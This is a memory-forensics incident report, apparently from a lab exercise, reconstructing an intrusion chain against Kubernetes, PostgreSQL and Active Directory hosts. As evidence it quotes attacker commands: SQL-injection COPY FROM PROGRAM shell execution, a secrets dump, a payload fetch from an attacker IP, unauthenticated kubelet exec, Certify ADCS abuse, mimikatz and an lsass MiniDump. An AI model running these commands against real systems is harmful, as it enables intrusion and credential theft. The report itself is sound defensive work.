# Attack Chain — Memory Forensics

How the memory evidence contributes to the reconstructed ARTEX/Mizan intrusion. Steps that memory
**independently proves** are marked **[mem]**; steps carried over from wire/log/disk evidence are
marked **[corroborated]**. Finding IDs refer to `findings.md` (MF-nn); timeline IDs to `timeline.md` (MT-nn).

```
[1] External recon / SQLi delivery
     attacker 37.27.52.19 (artex.agenticir.si) → App Gateway 10.10.4.4 → web01 → lnx01 API
     [corroborated: NF wire]  [mem: MF-02 nginx XFF request lines]

[2] SQL injection → OS command execution on lnx01 (PostgreSQL)
     COPY <tbl> FROM PROGRAM 'sh -c "…"'  (tables artx_5867cd31 / i189_out / artex_out)
     [mem: MF-01 — verbatim payloads in postgres pid 1133 heap]
        └─ commands run as OS user postgres in the mizanpay container
           └─ staged artefacts: /tmp/artex/, /tmp/i267/, /tmp/i271/api.log.b64  [mem: MT-14]

[3] Credential & cluster discovery
     - fetch kubeconfig / cluster creds: kubectl --kubeconfig /tmp/i267/kc get secrets -A -o yaml
       → /tmp/i267/allsec.yaml ; get cm -A → /tmp/i267/allcm.yaml        [mem: MF-08]
     - kube-system/k8s02.node-password.k3s referenced                          [mem: MF-09]
     - RBAC denial for system:serviceaccount:payments:deployer                 [mem: MF-09]
     - payload staging fetch http://37.27.52.19:8800/lib.tgz (FAILED, code 000) [mem: MF-11]

[4] Lateral movement → Kubernetes node/pod execution
     curl -sk -m60 -X POST https://10.10.3.11:10250/run/payments/mizanpay-api-…/api?cmd=python3 …
     [mem: MF-03 in mizanpay-api pid 1599]
        └─ kubelet :10250 accepts unauthenticated exec on k8s02  [mem: MF-04 — 5× POST /run/… in k3s-agent pid 882]
        └─ recon scripts pushed into pods: /tmp/ec.b64 (endpoint/etcd probe) + /tmp/kapi.b64 (k8s API + SSRR)
           [mem: MF-04]
        └─ in-pod execs: cmd=id into kyc-docs + mizanpay-api ; KYC IDOR probe reading KYC_API_KEY  [mem: MF-05]

[5] Business-objective access (settlement / KYC)
     - poisoned workload settlement-engine:1.4.0 carries the bank integration creds:
       SMB_USER=svc_settle, SMB_DOMAIN=MIZAN, SMB_PASSWORD=<redacted>,
       SMB_SHARE=\\fs01.corp.mizanchain.com\Treasury\Settlements, BANK_SFTP_HOST=sftp.bank099.example
       [mem: MF-06]  [corroborated: prior triage]
     - plaintext Secret payments/settlement-bank resident in k8s01 control-plane memory [mem: MF-07]
     - attacker note: "\\fs01\Treasury\Settlements as MIZAN\svc_settle, mark the transfers settled" [mem: MF-12]

[6] Domain / ADCS path
     Certify.exe request --ca ca01 --template MizanVPNUser --upn adm.r.cruz@corp.mizanchain.com
     [corroborated: NF]   [mem: dc01 strings MF-16 — ESC1/`MizanVPNUser`/PKINIT markers;
                          ca01 strings MF-17 — Rubeus/Certify toolkit]

[6b] Fleet credential harvesting on the workstations (ws02–ws07)
     - put.ASHX collector uploader resident (ws02/ws04/ws05) → web01 drop   [mem: MF-19]
     - mimikatz `sekurlsa::logonpasswords` / `sekurlsa::tickets /export`, and
       rundll32 comsvcs.dll MiniDump → C:\Temp\loot\ws02\mimi\lsass.dmp
       [mem: MF-19 — ws02 Defender engine log, exact times 22:09–23:25Z]

[7] Persistence / latent access
     - lnx01: python3 /tmp/up.py 9911 (pid 156617) still running ~12 h post-run  [mem: MF-10]
     - k8s02 pod: staged /tmp/tk.py executed in-pod                                   [mem: MF-05]

[8] Cloud re-entry → DC-side execution (dc01)  [mem: MF-21]
     - RunCommandExtension.exe → cmd.exe → powershell -File script51.ps1 alive as SYSTEM
       (created 2026-12-06T22:26:47Z, still resident at the 04:24Z capture)
     - VSSVC.exe active 20:25:03–20:34:16Z = the `ntdsutil` IFM window that produced `C:\Temp\artx`
     - no attacker service; netscan empty; malfind RWX only in managed/JIT + the live
       PowerShell/RunCommand chain

[9] File-server hybrid-identity pivot (fs01)  [mem: MF-22]
     - inbound RDP **session 2** from ws01 (10.10.2.10) as MIZAN\adm.r.cruz
       (winlogon 6380 @ 20:39:17Z, explorer 20:39:22Z, lock 20:49:40Z)
     - AADConnectProvisioningAgent.exe PID 9984 re-spawned **23:02:47Z** = the playbook's
       Provisioning-Agent service restart (disk DF-53)
     - no `RunCommand`/`powershell` process resident (playbook ended 00:00:49Z, before capture);
       no attacker service; netscan empty; malfind negative (no injected PE)
```

## What memory adds over the wire/log record

1. **Proof of RCE (not just DB access):** MF-01 shows the exact `COPY … FROM PROGRAM` payloads and
   their shell output literally in the PostgreSQL backend heap.
2. **The kubelet (10250) abuse primitive:** MF-03/MF-04 capture the request/response side of the
   unauthenticated kubelet exec — the mechanism, not just the resulting traffic.
3. **Credential material at rest:** MF-06/MF-07 show the bank integration credentials are present in
   the workload spec and in control-plane memory, explaining the attacker's `\\fs01\…\Settlements` focus.
4. **Attacker tooling/scripts:** MF-04/MF-05 recover the actual scripts (recon, KYC IDOR probe) that
   are not otherwise on disk.
5. **Latent persistence:** MF-10 finds a backdoor process that survived the attack window.
6. **Live cloud execution (dc01):** MF-21 catches the Azure RunCommand→PowerShell chain *still running*
   as SYSTEM six hours after launch, independently confirming the disk `script51.ps1` hybrid-identity
   probe had not completed, and time-binds the credential burst to a VSS/IFM snapshot.
7. **Host-side interaction (fs01):** MF-22 independently shows the **interactive RDP side-session** into
   the file server (`adm.r.cruz` from ws01) and the **Provisioning-Agent restart** inside the playbook —
   corroborating the disk record without relying on it.

## Attribution guard

MF-13 records that egress01 memory contains the **lab's own** telemetry hosts
(`es/fleet/kibana.agentic-ir.com`) and the workload Key Vault (`kv-mizanpay-app.vault.azure.net`).
These are **not** attacker infrastructure and must not be attributed to ARTEX. `37.27.52.19`
(= `artex.agenticir.si`) remains the external attacker host of record; `57.150.59.97`
(`stmizanbackups.blob.core.windows.net`) is the lab's Azure Blob target and must **not** be treated as
exfiltration (see network `findings.md` NF-14).
